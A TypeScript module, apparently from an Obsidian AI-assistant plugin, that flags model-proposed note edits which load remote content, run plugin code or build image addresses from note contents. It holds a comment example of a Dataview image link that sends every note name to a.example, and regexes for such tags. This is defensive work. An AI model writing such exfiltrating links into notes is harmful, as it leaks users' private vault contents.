import { Code } from "./code-in-markdown";
import { t } from "./i18n";
import { addressIn, commandsAsText, decoded, isPlainLanguage, isQuietDrawing, namedBlocks, whatLoads } from "./safe-markdown";

/**
 * What a change would put into a note that does something by itself: loads a thing from the internet
 * when the note is opened, or is run by another plugin. An answer in the chat is made harmless
 * (safe-markdown.ts), but a note is the user's, and a picture from a web page or a `dataviewjs` block
 * may be just what was asked for. So nothing is taken out here. The diff names it, for the model may
 * have it from a page someone clipped, and an address can carry words of the vault to a stranger.
 *
 * Only what is new is named. What the note had before, also at another place, is not.
 */
export interface Risk {
	/** `loads`: from the internet. `runs`: by a plugin, if it is there. `asks`: a query that can draw pictures, with an address made of what is in the notes. */
	kind: "loads" | "runs" | "asks";
	/** The computer it is loaded from, the language of a block of code, or the sign of a command; "" when it cannot be told. */
	what: string;
	/** The same thing at another place, or written with other spaces, has the same key: the address, or the words of the code. */
	key: string;
	/** Where it starts in the text. */
	at: number;
}

/**
 * Blocks that only list or draw what is in the vault. (Any other language that is not one of a
 * program is named: whether a plugin knows it, and what that does with it, cannot be known here.)
 */
const QUIET_BLOCKS = /^(?:dataview|tasks|query|base|bases|toc|table-of-contents|chart|abc)$/i;
/** A block whose words are drawn like those of a note. */
const NOTE_IN_A_BLOCK = /^ad-[\w-]+$/i;
/** How much of the words behind a `<code>` is looked at. */
const FAR = 2000;

const squeezed = (s: string) => s.replace(/\s+/g, " ").trim();
const unquoted = (s: string) => squeezed(s.replace(/^[\s>]+/gm, ""));

/** The host of an address, as it is read aloud in a question: without a user's name and a port. */
function hostOf(address: string): string {
	// (A browser makes "https://a.example" of "https:a.example" too.)
	const m = /^(?:(?:https?|ftp|wss?):[\\/]*|(?:[a-z][a-z0-9+.-]*:)?[\\/]{2,})(?:[^\\/?#]*@)?([^\\/?#:]+)/i.exec(address);
	return m ? m[1].toLowerCase().slice(0, 80) : "";
}

/**
 * Whether a query can draw a picture: Dataview draws the strings of a table as markdown, and a base has image(). With
 * `"![](https://a.example/?" + file.name + ")"` the name of every note goes to that computer. The address may be put
 * together from pieces, so the beginning of a picture is enough. Ordinary queries have none, only brackets and
 * addresses that are compared with something (`regexmatch("[0-9]", …)`, `contains(source, "https://…")`).
 */
const DRAWS_MORE = /!\s{0,3}\[|\]\(|<\/?(?:img|image|i?frame|video|audio|source|object|embed|link|style|svg|input|script|div|span|table)\b|!["']|\b(?:image|html)\(\s{0,9}["']/i;
const drawsMore = (query: string) => DRAWS_MORE.test(query);

/** The words of a drawing without the lines that say where a click leads: nothing is loaded for those. */
const drawnOnly = (drawing: string) => drawing.replace(/^[ \t>]*(?:click|links?)\b.*$/gim, "");
/** Ways to write an address so that it cannot be read here. */
const WRITTEN_ODDLY = /\\u[0-9a-f]{4}|%[0-9a-f]{2}|[^\s>][^\S\n]*%%\{|\b(?:properties|details)\b/i;

/** What a block of code in this language does. `look`: how deep in blocks that are drawn like a note it stands, and how much more is read of all of them. */
function ofBlock(info: string, words: string, at: number, look: Look): Risk[] {
	if (isPlainLanguage(info)) return [];
	const language = /^\{?\.?([^\s{}:,(=[]+)/.exec(info)?.[1] ?? info;
	const what = language.slice(0, 40);
	const key = `${language}\n${unquoted(words)}`;
	if (/^mermaid$/i.test(language)) {
		// Obsidian draws it itself, so it matters only when a picture can be in it.
		const drawing = drawnOnly(words);
		if (isQuietDrawing(drawing)) return [];
		const address = addressIn(drawing);
		return address || WRITTEN_ODDLY.test(drawing) ? [{ kind: "loads", what: hostOf(address), key: address || key, at }] : [];
	}
	if (NOTE_IN_A_BLOCK.test(language)) return look.depth > 2 ? [] : allIn(words, { depth: look.depth + 1, budget: look.budget }).map((r) => ({ ...r, at }));
	// "filter by function …" of Tasks is a program.
	if (QUIET_BLOCKS.test(language) && !(/^tasks$/i.test(language) && /\bby\s+function\b/i.test(words))) return drawsMore(words) ? [{ kind: "asks", what, key, at }] : [];
	return [{ kind: "runs", what, key, at }];
}

/** What Dataview does with code within a line: "$= …" is a program, "= …" a query. */
function ofInline(code: string, at: number): Risk[] {
	const words = squeezed(code);
	if (words.startsWith("$=")) return [{ kind: "runs", what: "$=", key: words, at }];
	return words.startsWith("=") && drawsMore(words) ? [{ kind: "asks", what: "=", key: words, at }] : [];
}

/** Templater's commands. It puts what they give into the note, also in a block of code. */
function commandsIn(text: string, code: Code): Risk[] {
	const out: Risk[] = [];
	for (let at = text.indexOf("<%"); at >= 0; ) {
		const end = text.indexOf("%>", at);
		if (end < 0) break;
		const command = text.slice(at, end);
		// Never Templater's: "<%= x %>" and "<%# x %>" of other templates; in code "<% if (x) { %>" and "<% } %>", which a web
		// developer keeps there; and what lies between two marks that are only spoken of ("`<%` and `%>`").
		const others = /^<%[=#@%]/.test(command) || (code.kind(at) === "code" && (/^<%[-_]?\s*(?:\}|(?:if|for|while|else|switch)\b)/.test(command) || (command.length < 60 && /^<%["'`\s]*(?:[\p{L}…,.&+-]+)?["'`\s]*$/u.test(command))));
		if (!others) out.push({ kind: "runs", what: "<%", key: squeezed(command), at });
		at = text.indexOf("<%", end);
	}
	// "&lt;%+ … %>" is one as well once it is drawn.
	if (out.length === 0 && commandsAsText(text) !== text) out.push({ kind: "runs", what: "<%", key: "<%", at: 0 });
	return out;
}

/** Where a block ends is in doubt in some texts, and each one then goes on to the end. So the signs of all blocks together are counted. */
interface Look {
	depth: number;
	budget: { left: number };
}
const budgetFor = (text: string) => ({ left: 4 * text.length + 20_000 });

function allIn(text: string, look: Look): Risk[] {
	const out: Risk[] = whatLoads(text).map(({ at, address }) => ({ kind: "loads", what: hostOf(address), key: address, at }));
	const blocks = /`|~~~|<code\b|\$=/i.test(text);
	if (!blocks && !/%|&percnt;/i.test(text)) return out;
	const code = new Code(text);
	if (blocks) {
		for (const { line, at, info } of namedBlocks(code)) {
			const words = code.blockText(line).split("\n").slice(1).join("\n");
			look.budget.left -= words.length + 50;
			if (look.budget.left < 0) {
				// No note that a person can read is like that.
				out.push({ kind: "runs", what: info.slice(0, 40), key: info, at });
				break;
			}
			out.push(...ofBlock(info, words, at, look));
		}
		for (const [s, e] of code.allInline()) out.push(...ofInline(text.slice(s, e).replace(/^`+|`+$/g, "").replace(/^\s*\n[\s>]*/, ""), s));
		// A block that only begins with "$=" is one for Dataview too, whatever its language.
		for (const at of code.wordsOfBlocks()) if (/^[\s>]*\$=/.test(text.slice(at, at + 200))) out.push(...ofInline(text.slice(at, at + 200).split("\n")[0], at));
		// In a comment with a footnote, which Obsidian shows, code goes on over the beginning of a block.
		for (const m of text.matchAll(/`(?=[\s>]{0,200}\$=)/g)) if (code.kind(m.index + 1) === "doubt" || code.inNotedComment(m.index)) out.push({ kind: "runs", what: "$=", key: squeezed(text.slice(m.index + 1, m.index + 200)), at: m.index });
		// Plugins look at the page, where code written as HTML is code.
		for (const m of text.matchAll(/<code\b([^>]{0,200})>/gi)) {
			if (code.kind(m.index) === "code") continue;
			const words = decoded(text.slice(m.index + m[0].length, m.index + m[0].length + FAR).split(/<\/code/i)[0]);
			const language = /\blanguage-([^\s"']+)/i.exec(decoded(m[1]))?.[1];
			out.push(...(language ? ofBlock(language, words, m.index, look) : ofInline(words, m.index)));
		}
	}
	out.push(...commandsIn(text, code));
	return out.sort((a, b) => a.at - b.at);
}

/** Everything in a note that would load something or be run, in the order of the text. */
export function risksIn(text: string): Risk[] {
	return allIn(text, { depth: 0, budget: budgetFor(text) });
}

/** What of it `after` has and `before` has not, each thing once. */
export function newRisks(before: string, after: string): Risk[] {
	const now = risksIn(after);
	if (now.length === 0) return [];
	const id = (r: Risk) => `${r.kind} ${r.key}`;
	const there = new Map<string, number>();
	for (const r of risksIn(before)) there.set(id(r), (there.get(id(r)) ?? 0) + 1);
	const out = new Map<string, Risk>();
	for (const r of now) {
		const left = there.get(id(r)) ?? 0;
		if (left > 0) there.set(id(r), left - 1);
		else if (!out.has(id(r))) out.set(id(r), r);
	}
	return Array.from(out.values());
}

/** An address can be as long as a note. */
const ADDRESS_SHOWN = 160;

/** What one of them is, in words. */
export function riskText(risk: Risk): string {
	if (risk.kind === "loads") {
		if (!risk.what) return t("approve.risk.loadsSomewhere");
		return t("approve.risk.loads", { host: risk.what, address: risk.key.length > ADDRESS_SHOWN ? `${risk.key.slice(0, ADDRESS_SHOWN)}…` : risk.key });
	}
	if (risk.kind === "asks") return t("approve.risk.query", { language: risk.what });
	if (risk.what === "<%") return t("approve.risk.templater");
	if (risk.what === "$=") return t("approve.risk.inline");
	return t(/^(?:dataviewjs|js-engine|tasks)$/i.test(risk.what) ? "approve.risk.script" : "approve.risk.block", { language: risk.what });
}

/**
 * Whether a change may be written without its diff where the user approved all of them: not one that brings something of this
 * kind. An address the user typed is theirs (`typed`: their own words, without what they quoted or attached), but only
 * letter for letter: with "?d=…" behind it, it is another one.
 */
export function mayPassUnseen(req: { tool: string; before: string; after: string }, typed = ""): boolean {
	if (req.tool === "move_note") return true;
	const theirs = new Set(typed.split(/[\s<>()"']+/).flatMap((word) => [word, word.replace(/[.,;:!?]+$/, "")]));
	return newRisks(req.before, req.after).every((r) => r.kind === "loads" && theirs.has(r.key));
}

/** Shown over such a diff, which the user did not expect. */
export const RISKY_WRITE_CAUTION = "Changes are written without asking here. This one is shown because of what it would put into the note.";
